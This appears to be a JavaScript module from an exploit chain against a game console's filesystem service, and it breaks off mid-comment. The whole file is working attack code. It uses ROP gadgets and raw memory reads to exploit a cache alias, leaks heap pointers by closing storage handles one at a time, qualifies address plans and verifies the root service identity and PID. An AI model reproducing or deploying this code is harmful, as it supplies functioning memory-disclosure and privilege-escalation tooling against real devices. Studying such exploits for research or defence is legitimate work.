import coreRuntime, {waitMs} from "../runtime.mjs";
import {isVerboseLogging, verboseLog} from "../logger.mjs";
import {closeWordView, openWordView} from "../helpers/scan.mjs";

const {
    CachePlan,
    GADGET_MEMSET,
    allocPage,
    call_rop,
    closeHandle,
    hex32,
    ipcStorageGetSize,
    ipcStorageRead,
    openContentStorage,
    read64
} = coreRuntime;

// ----- Address discovery (S15 to S19) -----

/**
 * S15: open and prime the extra storages that later act as release neighbors.
 * They are opened after the alias, so their caches land at higher heap addresses,
 * inside the alias window.
 */
export async function prepareReleaseNeighbors({
    config,
    candidateHandle,
    aliasInstalled,
    copyStepsCompleted,
    rootSession
}) {

    /*
     * This value caps the sampling work, it is not a required handle count. When a
     * later open fails, the handles primed so far are kept, so discovery can still
     * use the partial neighborhood.
     */
    const MAX_EXTRA_NEIGHBORS = 8;
    const eligible = Boolean(candidateHandle &&
        (aliasInstalled || copyStepsCompleted > 0));
    const extraStorages = [];
    let attemptedStorages = 0;
    let failureReason = null;

    if (!eligible) {
        return {ok: true, eligible, extraStorages, attemptedStorages,
            expectedStorages: MAX_EXTRA_NEIGHBORS, failureReason};
    }

    /*
     * Prime each storage with 16 reads, one per 0x4000-byte block, before taking
     * the release snapshots. The storages were opened after the alias, so their
     * caches sit inside its window.
     */
    const PRIME_BLOCKS = 16;
    const extraPrimeBuffer = allocPage(0x1000);

    for (let neighborIndex = 0; neighborIndex < MAX_EXTRA_NEIGHBORS; neighborIndex++) {
        attemptedStorages++;
        const storageHandle = openContentStorage(rootSession);

        if (!storageHandle) {
            failureReason = "storage-open-failed-at-" + (neighborIndex + 1);
            break;
        }

        let primeOk = true;

        for (let blockIndex = 0; blockIndex < PRIME_BLOCKS; blockIndex++) {
            const readResult = ipcStorageRead(storageHandle,
                                              blockIndex * config.CONTROL_SIZE, 16,
                                              extraPrimeBuffer);

            if (readResult.error !== 0) {
                failureReason = "prime-read-failed-at-" + (neighborIndex + 1);
                primeOk = false;
                break;
            }
        }

        if (!primeOk) {
            closeHandle(storageHandle);
            break;
        }

        extraStorages.push(storageHandle);
    }

    return {ok: true, eligible, extraStorages, attemptedStorages,
        expectedStorages: MAX_EXTRA_NEIGHBORS, failureReason};
}

/** S16: capture the initial cache window before any neighbor is closed. */
export async function captureReleaseBaseline({
    config,
    candidateHandle,
    primeHex,
    helpers,
    reuse = null
}) {
    /*
     * A blind-sweep retry passes the first sweep's two buffers back in: both pages stay live
     * after a sweep, and the memset below erases whatever the sweep left in them, so a
     * re-capture costs no second 2 MiB pair.
     */
    const previousBuffer = reuse?.previousBuffer ||
        allocPage(config.CACHE_READ_SIZE + 0x2000);
    const currentBuffer = reuse?.currentBuffer ||
        allocPage(config.CACHE_READ_SIZE + 0x2000);

    /*
     * Compare the live buffers in place. Copying two MiB per release round would
     * add millions of read8 calls to a sweep that is already qualified.
     */
    call_rop(GADGET_MEMSET, previousBuffer, 0xA5n,
             BigInt(config.CACHE_READ_SIZE));
    const read0 = ipcStorageRead(candidateHandle, config.ALIAS_OFFSET,
                                 config.CACHE_READ_SIZE, previousBuffer);

    let prevEnd = 0;
    let prefix0Ok = false;
    let snapshotOk = false;

    if (read0.error === 0) {
        const prefix0 = helpers.readHexBytes(previousBuffer, 16);
        prefix0Ok = prefix0 === primeHex;

        prevEnd = config.CACHE_READ_SIZE;
        const last0 = helpers.readHexBytes(previousBuffer + BigInt(config.CACHE_READ_SIZE - 16), 16);

        if (last0 === "a5a5a5a5a5a5a5a5a5a5a5a5a5a5a5a5") {
            let low = config.CONTROL_SIZE;
            let high = config.CACHE_READ_SIZE;

            while (low < high) {
                const middle = ((low + high) >>> 1) & ~7;

                if (read64(previousBuffer + BigInt(middle)) ===
                    0xA5A5A5A5A5A5A5A5n) {
                    high = middle;
                } else {
                    low = middle + 8;
                }
            }
            prevEnd = low;
        }

        // Skip the first cache block, then require one full block after it.
        const minimumScanSpan = config.CONTROL_SIZE * 2;
        snapshotOk = prefix0Ok && prevEnd >= minimumScanSpan;
    }

    return {ok: true, previousBuffer, currentBuffer, prevEnd, snapshotOk,
        readError: read0.error, prefixMatches: prefix0Ok};
}

/** S17: close the neighbors one by one, and rank the pointers each release reveals. */
export async function releaseNeighborsAndFindPointers({
    config,
    candidateHandle,
    primeHex,
    extraStorages,
    baseline,
    helpers
}) {

    /*
     * Closing one neighbor at a time keeps its cache effect isolated between two
     * snapshots. The original worker handles stay open for the later waves.
     */
    const extraStorageHandles = extraStorages.slice();
    const pointerCandidates = [];
    let releaseRounds = 0;
    let totalChangedLinks = 0;
    let stopReason;

    if (!baseline.snapshotOk) {
        stopReason = "baseline-not-qualified";
    } else if (extraStorageHandles.length === 0) {
        stopReason = "no-neighbors";
    } else {
        stopReason = null;
    }

    if (baseline.snapshotOk) {
        if (isVerboseLogging()) {
            const windowSizeReply = ipcStorageGetSize(candidateHandle);
            let windowFits = "no";

            if (windowSizeReply.error === 0 &&
                config.ALIAS_OFFSET + config.CACHE_READ_SIZE <= windowSizeReply.size) {
                windowFits = "yes";
            }

            await verboseLog("CACHE WINDOW: alias=0x" + config.ALIAS_OFFSET.toString(16) +
                " read=0x" + config.CACHE_READ_SIZE.toString(16) +
                " storage=0x" + windowSizeReply.size.toString(16) +
                " fit=" + windowFits);
        }

        /*
         * Observation only. A window that landed in fsp-srv's caches carries 0x4000 block
         * capacities, 0x5A0 bucket tables and aligned block pointers; one that landed in
         * NCA bytes carries almost none. Comparing this score across runs is how the block
         * placement stops being invisible. Normal mode never prints it, so it pays no reads.
         */
        if (isVerboseLogging()) {
            const scoreEnd = Math.min(baseline.prevEnd, config.WINDOW_SCORE_BYTES);
            const score = scoreCaptureWindow(offset => read64(baseline.previousBuffer + BigInt(offset)),
                                             config.CONTROL_SIZE, scoreEnd, config.WINDOW_SCORE_STRIDE);

            await verboseLog("WINDOW SCORE: sampled=0x" + scoreEnd.toString(16) +
                " of 0x" + baseline.prevEnd.toString(16) + " · words=" + score.words +
                " · caps=" + score.caps + " · tables=" + score.tables +
                " · ptrs=" + score.ptrs + " · blockPtrs=" + score.blockPtrs);

            /*
             * The score above samples the first 256 KiB only. The per-band breakdown shows whether
             * the rest of the window is as barren and where the pointers sit: the 53 candidates of
             * the 2026-12 corpus all fell inside the first 512 KiB.
             */
            const bandParts = [];

            for (let bandStart = 0; bandStart < baseline.prevEnd; bandStart += config.WINDOW_SCORE_BYTES) {
                const bandEnd = Math.min(bandStart + config.WINDOW_SCORE_BYTES, baseline.prevEnd);
                const scoreStart = Math.max(bandStart, config.CONTROL_SIZE);
                const bandScore = scoreCaptureWindow(offset => read64(baseline.previousBuffer + BigInt(offset)),
                                                     scoreStart, bandEnd, config.WINDOW_BAND_STRIDE);
                bandParts.push("0x" + scoreStart.toString(16) + ":ptrs=" + bandScore.ptrs +
                    "/blockPtrs=" + bandScore.blockPtrs + "/caps=" + bandScore.caps);
            }

            await verboseLog("WINDOW BANDS: " + bandParts.join(" · "));
        }
    }

    let readError = null;
    let prevEnd = baseline.prevEnd;
    const snapshotOk = baseline.snapshotOk;
    let bufPrev = baseline.previousBuffer;
    let bufCur = baseline.currentBuffer;
    let viewPrev = null;
    let viewCur = null;
    let monitoringRounds = 0;

    /*
     * One words view per snapshot buffer, opened once for the whole sweep: both buffers stay
     * live across the rounds and the scan reads every changed block word by word. A refused
     * view leaves null and the scan stays on the read64 path.
     */
    if (snapshotOk) {
        viewPrev = openWordView(bufPrev, config.CACHE_READ_SIZE);
        viewCur = openWordView(bufCur, config.CACHE_READ_SIZE);

        if (!viewPrev || !viewCur) {
            closeWordView(viewPrev);
            closeWordView(viewCur);
            viewPrev = null;
            viewCur = null;
        }
    }

    try {
        if (snapshotOk) {
            const neighbors = [];

            for (let extraIndex = 0; extraIndex < extraStorageHandles.length; extraIndex++) {
                neighbors.push({name: "extra" + extraIndex,
                    handle: extraStorageHandles[extraIndex]});
            }

            for (let releaseIndex = 0; releaseIndex < neighbors.length && snapshotOk; releaseIndex++) {
                const neighbor = neighbors[releaseIndex];
                closeHandle(neighbor.handle);

                if (neighbor.name.indexOf("extra") === 0) {
                    const extraStorageIndex = parseInt(neighbor.name.slice(5));
                    extraStorageHandles[extraStorageIndex] = 0;
                }

                call_rop(GADGET_MEMSET, bufCur, 0xA5n,
                         BigInt(config.CACHE_READ_SIZE));
                const readN = ipcStorageRead(candidateHandle, config.ALIAS_OFFSET,
                                             config.CACHE_READ_SIZE, bufCur);

                if (readN.error !== 0) {
                    stopReason = "snapshot-read-failed";
                    readError = readN.error;
                    break;
                }

                const scan = scanSnapshotChanges(bufPrev, bufCur, prevEnd, config,
                                                 primeHex, helpers,
                                                 {round: releaseIndex + 1, name: neighbor.name},
                                                 viewPrev, viewCur);

                for (let candidateIndex = 0; candidateIndex < scan.candidates.length; candidateIndex++) {
                    pointerCandidates.push(scan.candidates[candidateIndex]);
                }

                totalChangedLinks += scan.clCount;
                releaseRounds++;

                /*
                 * Observation only: which neighbour release moved bytes in the aliased read, and by
                 * how much. No decision reads this line.
                 */
                if (isVerboseLogging()) {
                    await verboseLog("DISCOVERY ROUND: release=" + releaseIndex + "/" +
                        neighbors.length + " neighbor=" + neighbor.name +
                        " delivered=0x" + scan.curEnd.toString(16) +
                        " changed=" + scan.clCount + " candidates=" + scan.candidates.length);
                }

                const tmp = bufPrev;
                bufPrev = bufCur;
                bufCur = tmp;
                const tmpView = viewPrev;
                viewPrev = viewCur;
                viewCur = tmpView;
                prevEnd = scan.curEnd;
            }
        }

        if (snapshotOk && pointerCandidates.length === 0 &&
            config.MONITORING_ROUNDS > 0 && releaseRounds > 0) {
            for (let monitorIndex = 0;
                monitorIndex < config.MONITORING_ROUNDS && snapshotOk;
                monitorIndex++) {
                await waitMs(10);

                call_rop(GADGET_MEMSET, bufCur, 0xA5n,
                         BigInt(config.CACHE_READ_SIZE));
                const readM = ipcStorageRead(candidateHandle, config.ALIAS_OFFSET,
                                             config.CACHE_READ_SIZE, bufCur);

                if (readM.error !== 0) {
                    stopReason = "monitor-snapshot-read-failed";
                    readError = readM.error;
                    break;
                }

                const mscan = scanSnapshotChanges(bufPrev, bufCur, prevEnd, config,
                                                  primeHex, helpers,
                                                  {round: releaseRounds + monitorIndex + 1,
                                                      name: "monitor" + monitorIndex},
                                                  viewPrev, viewCur);

                for (let candidateIndex = 0;
                    candidateIndex < mscan.candidates.length;
                    candidateIndex++) {
                    pointerCandidates.push(mscan.candidates[candidateIndex]);
                }

                totalChangedLinks += mscan.clCount;
                monitoringRounds++;

                if (isVerboseLogging()) {
                    await verboseLog("DISCOVERY ROUND: monitor=" + monitorIndex +
                        " delivered=0x" + mscan.curEnd.toString(16) +
                        " changed=" + mscan.clCount + " candidates=" + mscan.candidates.length);
                }

                const mtmp = bufPrev;
                bufPrev = bufCur;
                bufCur = mtmp;
                const mtmpView = viewPrev;
                viewPrev = viewCur;
                viewCur = mtmpView;
                prevEnd = mscan.curEnd;

                if (pointerCandidates.length > 0) {
                    break;
                }
            }
        }
    } finally {
        closeWordView(viewPrev);
        closeWordView(viewCur);
    }

    pointerCandidates.sort(function(a, b) {
        if (b.strength !== a.strength) {
            return b.strength - a.strength;
        }

        if (a.target < b.target) {
            return -1;
        } else if (a.target > b.target) {
            return 1;
        }

        return a.offset - b.offset;
    });
    return {ok: true, extraStorages: extraStorageHandles, pointerCandidates,
        releaseRounds, monitoringRounds, totalChangedLinks, stopReason,
        readError};
}

/**
 * S18 and S19: read the candidate back, qualify one address plan, then prove the
 * root identity by reading it. Nothing here writes to the target.
 *
 * The stages run in a fixed order because each one narrows the next: ranked
 * pointers, a plan per candidate, the alias recheck, the bucket period, the
 * address reads, the metadata pages, and last the root identity.
 */
export async function qualifyAddressPlan({
    config,
    helpers,
    addressCopy,
    aliasInstalled,
    candidateHandle,
    collectTimingProfile = false,
    reportProgress = null,
    shouldStop = null,
    pointerCandidates,
    primeHex,
    rootSession,
    savedHandle,
    storageHandle,
}) {
    let addressPlan = null;
    let addressReadVerified = false;
    let metadataAnchorChecks = 0;
    let metadataPageChecks = 0;
    let metadataPageProbes = 0;
    let rootCandidateScans = 0;
    let rootPidRead = false;
    let verifiedIdentityTargets = null;
    let domainSession = null;
    let rootCandidateRetryable = false;
    let rootStageVerified = false;
    let selectedAddressCandidate = null;
    let addressFailureReason = null;
    let addressFailureDetail = null;
    let changedLinkCandidates = 0;
    let validAddressPlans = 0;
    let addressAliasRequalified = null;
    let bucketPeriodQualified = null;
    let storageSizeError = null;
    const timingProfile = collectTimingProfile ? Object.create(null) : null;
    let addressCandidatesTested = 0;

    if (!candidateHandle) {
        addressFailureReason = "candidate-storage-unavailable";
    } else if (!aliasInstalled) {
        addressFailureReason = "cache-alias-not-installed";
    } else if (!pointerCandidates.length) {
        addressFailureReason = "no-pointer-candidates";
    }

    if (candidateHandle && aliasInstalled && pointerCandidates.length > 0) {
        let knownPointers = [];
        const knownTargetSet = {};

        for (let pointerIndex = 0; pointerIndex < pointerCandidates.length; pointerIndex++) {
            const pointerItem = pointerCandidates[pointerIndex];

            if (pointerItem.strength !== 3 || !pointerItem.changedLink) {
                continue;
            }

            const targetKey = pointerItem.target.toString();

            if (knownTargetSet[targetKey]) {
                continue;
            }

            knownTargetSet[targetKey] = true;
            knownPointers.push(pointerItem);
        }

        /*
         * Strongest evidence first, ties broken by target address. A ranked
         * pointer stays a candidate until its read guards pass.
         */
        knownPointers.sort(function(a, b) {
            if (a.target < b.target) {
                return -1;
            } else if (a.target > b.target) {
                return 1;
            }

            return a.offset - b.offset;
        });
        changedLinkCandidates = knownPointers.length;

        if (knownPointers.length > config.MAX_ADDRESS_CANDIDATES) {
            knownPointers = knownPointers.slice(0, config.MAX_ADDRESS_CANDIDATES);
        }

        if (knownPointers.length === 0) {
            addressFailureReason = "no-strength-3-changed-link-target";
        } else {
            const sizeReply = ipcStorageGetSize(candidateHandle);

            if (sizeReply.error !== 0 || !sizeReply.size ||
                !Number.isSafeInteger(sizeReply.size)) {
                addressFailureReason = "storage-size-unavailable";
                storageSizeError = sizeReply.error;
            } else {
                const candidatePlans = [];
                const rejectedPlans = [];
                const allPointerTargets = pointerCandidates.map(function(item) {
                    return Number(item.target);
                });

                for (let pointerIndex = 0; pointerIndex < knownPointers.length; pointerIndex++) {
                    let candidatePlan = null;

                    try {
                        candidatePlan = CachePlan.buildLowerWindowPlan(Number(knownPointers[pointerIndex].target), sizeReply.size,
                                                                       0x28000, allPointerTargets);
                    } catch (planError) {
                        rejectedPlans.push({candidate: knownPointers[pointerIndex],
                            reason: "plan: " + String(planError?.message || planError)});
                        continue;
                    }

                    const encodingControl = helpers.checkAddressHeaderEncoding(candidatePlan.bytes, {savedHandle});

                    if (!encodingControl.ok) {
                        rejectedPlans.push({candidate: knownPointers[pointerIndex],
                            reason: "encoding"});
                        continue;
                    }

                    candidatePlans.push({candidate: knownPointers[pointerIndex],
                        plan: candidatePlan});
                }

                validAddressPlans = candidatePlans.length;

                /*
                 * Observation only: which changed links the scan returned, where in the
                 * window each pointer sits and which release revealed it. Without this the
                 * log cannot tell whether the qualifying pointer came from the first release
                 * or a later one, nor where in the 2 MiB the scan could look instead.
                 */
                if (isVerboseLogging()) {
                    await verboseLog("ADDRESS POINTERS: candidates=" + pointerCandidates.length +
                        " · changed links=" + changedLinkCandidates +
                        " · ranked=" + knownPointers.length +
                        " · valid plans=" + candidatePlans.length +
                        " · rejected=" + rejectedPlans.length);

                    for (let planIndex = 0; planIndex < candidatePlans.length; planIndex++) {
                        await verboseLog("ADDRESS CANDIDATE " + (planIndex + 1) + "/" +
                            candidatePlans.length + ": " +
                            formatCandidateCoordinates(candidatePlans[planIndex].candidate));
                    }

                    for (let rejectedIndex = 0;
                        rejectedIndex < rejectedPlans.length; rejectedIndex++) {
                        await verboseLog("ADDRESS CANDIDATE rejected " + (rejectedIndex + 1) + "/" +
                            rejectedPlans.length + ": " +
                            formatCandidateCoordinates(rejectedPlans[rejectedIndex].candidate) +
                            " · reason=" + rejectedPlans[rejectedIndex].reason);
                    }
                }

                if (!candidatePlans.length) {
                    addressFailureReason = "no-valid-address-plans";
                }

                if (candidatePlans.length > 0) {
                    addressPlan = candidatePlans[0].plan;
                    const aliasRecheckBuf = allocPage(0x1000);
                    const aliasRecheck = ipcStorageRead(candidateHandle,
                                                        config.ALIAS_OFFSET, 16, aliasRecheckBuf);
                    const aliasRequalified = aliasRecheck.error === 0 &&
                        helpers.readHexBytes(aliasRecheckBuf, 16) === primeHex;
                    addressAliasRequalified = aliasRequalified;

                    if (!aliasRequalified) {
                        addressFailureReason = "alias-recheck-failed";
                        addressFailureDetail = "read=" + hex32(aliasRecheck.error);
                        addressPlan = null;
                    }

                    if (addressPlan) {
                        const periodStartedAt = collectTimingProfile ? Date.now() : 0;
                        const periodResult = await helpers.qualifyCacheBucketPeriod({
                            candidateHandle, primeHex, storageHandle, addressCopy,
                            shouldStop
                        });

                        addTimingDuration(timingProfile, "period", periodStartedAt);

                        addressCopy = periodResult.addressCopy;
                        bucketPeriodQualified = periodResult.ok;

                        if (!bucketPeriodQualified) {
                            addressFailureReason = "cache-bucket-period-unqualified";
                            addressPlan = null;
                        }
                    }

                    /*
                     * A changed pointer only seeds this search. Its allocator
                     * anchors have to validate before a layout is captured, and a
                     * mismatched anchor moves on to the next bounded candidate.
                     */
                    for (let addressCandidateIndex = 0;
                        addressPlan && !shouldStop?.() &&
                            addressCandidateIndex < candidatePlans.length;
                        addressCandidateIndex++) {
                        const addressCandidate = candidatePlans[addressCandidateIndex];
                        addressPlan = addressCandidate.plan;
                        addressCandidatesTested++;
                        const addressLabel = "candidate " + (addressCandidateIndex + 1) + "/" +
                            candidatePlans.length;

                        const addressReadStartedAt = collectTimingProfile ? Date.now() : 0;
                        const candidateResult = await helpers.verifyAddressCandidate(addressPlan,
                                                                                     addressLabel,
                                                                                     addressCandidateIndex + 1, {
                                                                                         config, addressPlan,
                                                                                         candidateHandle, storageHandle,
                                                                                         addressCopy, shouldStop
                                                                                     });

                        addTimingDuration(timingProfile, "addressReads", addressReadStartedAt);

                        addressPlan = candidateResult.addressPlan;
                        addressCopy = candidateResult.addressCopy;

                        if (candidateResult.verified) {
                            addressReadVerified = true;
                            selectedAddressCandidate = addressCandidate.candidate;
                            rootCandidateRetryable = false;

                            if (reportProgress) {
                                await reportProgress("ADDRESS_SCAN: Address read passed for " +
                                    "metadata candidate " + (addressCandidateIndex + 1) + "/" +
                                    candidatePlans.length + "; scanning metadata.");
                            }

                            const metadataStartedAt = collectTimingProfile ? Date.now() : 0;
                            const metadataDiscovery =
                                await helpers.discoverMetadataAnchors(addressPlan,
                                                                      addressLabel, {config, addressPlan,
                                                                          candidateHandle, metadataAnchorChecks,
                                                                          reportProgress});

                            addTimingDuration(timingProfile, "metadata", metadataStartedAt);

                            addressPlan = metadataDiscovery.addressPlan;
                            metadataAnchorChecks = metadataDiscovery.metadataAnchorChecks;
                            const discoveredAnchorCount =
                                metadataDiscovery.anchors?.length || 0;

                            if (reportProgress) {
                                await reportProgress("ADDRESS_SCAN: Metadata candidate " +
                                    (addressCandidateIndex + 1) + "/" + candidatePlans.length + ": " +
                                    discoveredAnchorCount + " anchor(s) from " +
                                    (metadataDiscovery.externalLinkChecks || 0) + " link checks.");
                            }

                            if (!metadataDiscovery.ok) {
                                addressFailureReason = "metadata-anchor-discovery-failed";
                                addressFailureDetail = metadataDiscovery.error || "unknown";

                                if (metadataDiscovery.continueSeed &&
                                    addressCandidateIndex + 1 < candidatePlans.length) {
                                    continue;
                                }

                                break;
                            }

                            const tryNextSeed = metadataDiscovery.anchors.length === 0 &&
                                metadataDiscovery.continueSeed;

                            if (metadataDiscovery.anchors.length === 0) {
                                addressFailureReason = "no-metadata-anchors";
                                addressFailureDetail = "poolHypotheses=" +
                                    (metadataDiscovery.poolCandidates || 0) + "; externalLinkChecks=" +
                                    (metadataDiscovery.externalLinkChecks || 0);
                            }

                            let stopSeedScan = false;
                            let rootScansForSeed = 0;
                            const pageProbesBeforeSeed = metadataPageProbes;

                            for (let metadataAnchorIndex = 0; !shouldStop?.() &&
                                metadataAnchorIndex < metadataDiscovery.anchors.length &&
                                    rootCandidateScans < config.MAX_ROOT_LAYOUT_SCANS &&
                                    metadataPageProbes < config.MAX_METADATA_PAGE_PROBES;
                                metadataAnchorIndex++) {
                                const metadataAnchor = metadataDiscovery.anchors[metadataAnchorIndex];
                                metadataPageProbes++;
                                const pageStartedAt = collectTimingProfile ? Date.now() : 0;
                                const metadataPageResult = await helpers.qualifyMetadataPage(metadataAnchor,
                                                                                             addressLabel + " page " +
                                                                                                  (metadataAnchorIndex + 1) + "/" +
                                                                                                  metadataDiscovery.anchors.length,
                                                                                             allPointerTargets, {
                                                                                                 config, addressPlan,
                                                                                                 metadataPageProbes,
                                                                                                 storageHandle, candidateHandle,
                                                                                                 savedHandle, addressCopy,
                                                                                                 shouldStop
                                                                                             });

                                addTimingDuration(timingProfile, "pages", pageStartedAt);

                                addressPlan = metadataPageResult.addressPlan;
                                addressCopy = metadataPageResult.addressCopy;

                                if (!metadataPageResult.ok) {
                                    addressFailureReason = "metadata-page-guard-failed";
                                    addressFailureDetail = metadataPageResult.error ||
                                        "reciprocal-link or page guard rejected";

                                    if (metadataPageResult.continueScan) {
                                        continue;
                                    }

                                    stopSeedScan = true;
                                    break;
                                }

                                metadataPageChecks++;
                                rootCandidateRetryable = false;
                                rootCandidateScans++;
                                rootScansForSeed++;

                                if (reportProgress) {
                                    await reportProgress("ADDRESS_SCAN: Metadata page passed; checking FSP root identity.");
                                }

                                const rootStartedAt = collectTimingProfile ? Date.now() : 0;
                                try {
                                    const identityResult =
                                        await helpers.inspectFspIdentityTargetsReadOnly({
                                            config, addressPlan, candidateHandle,
                                            domainSession, rootCandidateRetryable,
                                            rootPidRead, rootSession,
                                            verifiedIdentityTargets,
                                            reportProgress
                                        });
                                    rootStageVerified = identityResult.ok;
                                    domainSession = identityResult.domainSession;
                                    rootCandidateRetryable = identityResult.rootCandidateRetryable;
                                    rootPidRead = identityResult.rootPidRead;
                                    verifiedIdentityTargets = identityResult.verifiedIdentityTargets;

                                    if (collectTimingProfile && identityResult.rootTiming) {
                                        const rootTiming = identityResult.rootTiming;
                                        addTimingValue(timingProfile, "rootClear", rootTiming.clearMs);
                                        addTimingValue(timingProfile, "rootRead", rootTiming.readMs);
                                        addTimingValue(timingProfile, "rootScan", rootTiming.scanMs);
                                        addTimingValue(timingProfile, "rootLookup", rootTiming.lookupMs);
                                        addTimingValue(timingProfile, "rootChunksRead", rootTiming.chunksRead);
                                        addTimingValue(timingProfile, "rootWordReads", rootTiming.wordReads);
                                        addTimingValue(timingProfile, "rootTailMs", rootTiming.tailMs || 0);
                                        addTimingValue(timingProfile, "rootViewMs", rootTiming.viewMs || 0);
                                        timingProfile.rootCapturePath = rootTiming.capturePath;
                                    }
                                } catch (rootError) {
                                    addressFailureReason = "root-inspection-failed";
                                    addressFailureDetail = rootError.message;
                                    rootStageVerified = false;
                                    rootCandidateRetryable = false;
                                } finally {
                                    addTimingDuration(timingProfile, "root", rootStartedAt);
                                }

                                if (rootStageVerified) {
                                    break;
                                }

                                if (rootCandidateRetryable) {
                                    continue;
                                }

                                stopSeedScan = true;
                                break;
                            }

                            if (!rootStageVerified && reportProgress &&
                                discoveredAnchorCount > 0) {
                                const pageProbesForSeed =
                                    metadataPageProbes - pageProbesBeforeSeed;

                                if (pageProbesForSeed > 0) {
                                    await reportProgress("ADDRESS_SCAN: Metadata page checks passed " + rootScansForSeed + "/" +
                                        pageProbesForSeed + " probes.");
                                } else {
                                    let limit = "metadata page probe limit";

                                    if (rootCandidateScans >= config.MAX_ROOT_LAYOUT_SCANS) {
                                        limit = "FSP root scan limit";
                                    }

                                    await reportProgress("ADDRESS_SCAN: Metadata page checks stopped at the " + limit + ".");
                                }
                            }

                            const seedVerdict = decideSeedVerdict({
                                addressCandidateIndex,
                                candidatePlans,
                                config,
                                metadataDiscovery,
                                metadataPageProbes,
                                rootCandidateRetryable,
                                rootCandidateScans,
                                rootScansForSeed,
                                rootStageVerified,
                                stopSeedScan,
                                tryNextSeed
                            });

                            if (seedVerdict === "continue") {
                                continue;
                            }

                            break;
                        }

                        if (!candidateResult.continueScan) {
                            addressFailureReason = "address-candidate-read-or-copy-failed";
                            break;
                        }

                        if (!candidateResult.verified) {
                            addressFailureReason = "address-read-guards-rejected-candidates";
                        }
                    }

                }
            }
        }
    } else {
        if (!addressFailureReason) {
            addressFailureReason = "address-plan-preconditions-not-met";
        }
    }

    /*
     * S19 runs inside the candidate loop above. This payload reads and compares
     * addresses through the candidate IStorage path, so every fsp-srv, domain and
     * clone IPC stays on the console.
     */
    if (!addressReadVerified) {
        if (!addressFailureReason) {
            addressFailureReason = "address-read-not-qualified";
        }
    } else if (!rootStageVerified) {
        addressFailureReason = "root-identity-not-verified";

        if (!addressFailureDetail && rootCandidateRetryable) {
            addressFailureDetail = "more-candidates-may-qualify";
        } else if (!addressFailureDetail && rootPidRead) {
            addressFailureDetail = "root-PID-read-but-identity-guards-rejected";
        }
    } else {
        addressFailureReason = null;
        addressFailureDetail = null;
    }

    return {ok: true, addressCopy, addressPlan, addressReadVerified,
        addressCandidatesTested, changedLinkCandidates, validAddressPlans,
        addressAliasRequalified, bucketPeriodQualified, storageSizeError,
        addressFailureReason, addressFailureDetail,
        metadataAnchorChecks, metadataPageChecks,
        metadataPageProbes, rootCandidateRetryable, rootCandidateScans,
        rootPidRead, rootStageVerified, selectedAddressCandidate, domainSession,
        verifiedIdentityTargets, timingProfile};
}

/** One verbose candidate line: where the changed pointer sits, who revealed it, what it held before. */
function formatCandidateCoordinates(candidate) {
    return "target=0x" + candidate.target.toString(16) +
        " · offset=0x" + candidate.offset.toString(16) +
        " · round=" + candidate.round +
        " · neighbor=" + candidate.neighbor +
        " · previous=0x" + candidate.previous.toString(16);
}

/** Add one phase duration to the timing profile, when collection is on. */
function addTimingDuration(timingProfile, key, startedAt) {
    if (!timingProfile) {
        return;
    }

    timingProfile[key] = (timingProfile[key] || 0) + Date.now() - startedAt;
}

/** Add a count the identity helper has already measured. */
function addTimingValue(timingProfile, key, value) {
    if (!timingProfile) {
        return;
    }

    timingProfile[key] = (timingProfile[key] || 0) + value;
}

/**
 * Decide what the seed loop does once a candidate finishes: try another seed, or
 * stop. The caps come first because they are absolute. The retry reasons follow,
 * because they only re-arm while candidates remain.
 */
function decideSeedVerdict({
    addressCandidateIndex,
    candidatePlans,
    config,
    metadataDiscovery,
    metadataPageProbes,
    rootCandidateRetryable,
    rootCandidateScans,
    rootScansForSeed,
    rootStageVerified,
    stopSeedScan,
    tryNextSeed
}) {
    const nextCandidateExists = addressCandidateIndex + 1 < candidatePlans.length;

    if (rootStageVerified) {
        return "stop";
    }

    if (rootCandidateScans >= config.MAX_ROOT_LAYOUT_SCANS) {
        return "stop";
    }

    if (metadataPageProbes >= config.MAX_METADATA_PAGE_PROBES) {
        return "stop";
    }

    if (metadataDiscovery.capReached) {
        return "stop";
    }

    if (metadataDiscovery.stopAfterAnchors) {
        return "stop";
    }

    if (rootCandidateRetryable && !stopSeedScan && nextCandidateExists) {
        return "continue";
    }

    if (tryNextSeed && nextCandidateExists) {
        return "continue";
    }

    if (!stopSeedScan && metadataDiscovery.anchors.length > 0 &&
        rootScansForSeed === 0 && nextCandidateExists) {
        return "continue";
    }

    return "stop";
}

/**
 * Count structure-like values in the captured window, to tell a window that landed in
 * fsp-srv's caches from one that landed in a barren region. The geometry comes from the
 * cache entry model: a descriptor carries 0x4000 at +0x28, the owner carries 0x5A0 at
 * +0x50, and block pointers are 8-byte values in [2^32, 2^39) aligned on 0x4000.
 *
 * Observation only: nothing decides from this score. `readWord` is a caller-supplied
 * reader so the host test can drive it over a synthetic buffer.
 */
export function scoreCaptureWindow(readWord, startOffset, endOffset, stride) {
    const score = {words: 0, caps: 0, tables: 0, ptrs: 0, blockPtrs: 0};
    let offset = startOffset;

    while (offset + 8 <= endOffset) {
        const value = readWord(offset);

        score.words++;

        if (value === 0x4000n) {
            score.caps++;
        } else if (value === 0x5A0n) {
            score.tables++;
        }

        if (value >= 0x100000000n && value < (1n << 39n)) {
            score.ptrs++;

            if (value % 0x4000n === 0n) {
                score.blockPtrs++;
            }
        }

        offset += stride;
    }

    return score;
}

function scanSnapshotChanges(bufPrev, bufCur, prevEnd, config, primeHex, helpers, roundInfo,
                             prevView = null, curView = null) {
    const prefixN = helpers.readHexBytes(bufCur, 16);
    const prefixNOk = prefixN === primeHex;
    let curEnd = config.CACHE_READ_SIZE;
    const lastN = helpers.readHexBytes(bufCur + BigInt(config.CACHE_READ_SIZE - 16), 16);

    if (lastN === "a5a5a5a5a5a5a5a5a5a5a5a5a5a5a5a5") {
        let low = config.CONTROL_SIZE;
        let high = config.CACHE_READ_SIZE;

        while (low < high) {
            const middle = ((low + high) >>> 1) & ~7;

            if (read64(bufCur + BigInt(middle)) ===
                0xA5A5A5A5A5A5A5A5n) {
                high = middle;
            } else {
                low = middle + 8;
            }
        }
        curEnd = low;
    }

    const effectiveEnd = Math.min(prevEnd, curEnd);
    const blocks = prevView && curView ?
        scanChangedBlocksWithWords(prevView.words, curView.words, effectiveEnd, config, roundInfo) :
        scanChangedBlocksWithRead64(bufPrev, bufCur, effectiveEnd, config, roundInfo);

    return {prefixOk: prefixNOk, prefix: prefixN, curEnd,
        blockCount: blocks.blockCount, changed: blocks.changed,
        clCount: blocks.clCount, candidates: blocks.candidates};
}

/**
 * Compare the two snapshot buffers block by block, reading the words through a
 * Uint32Array view instead of one ROP read64 per word (PLAT-10: 0.17 µs/word against
 * 1.46). Both halves compare as unsigned 32-bit values, which is the qword comparison
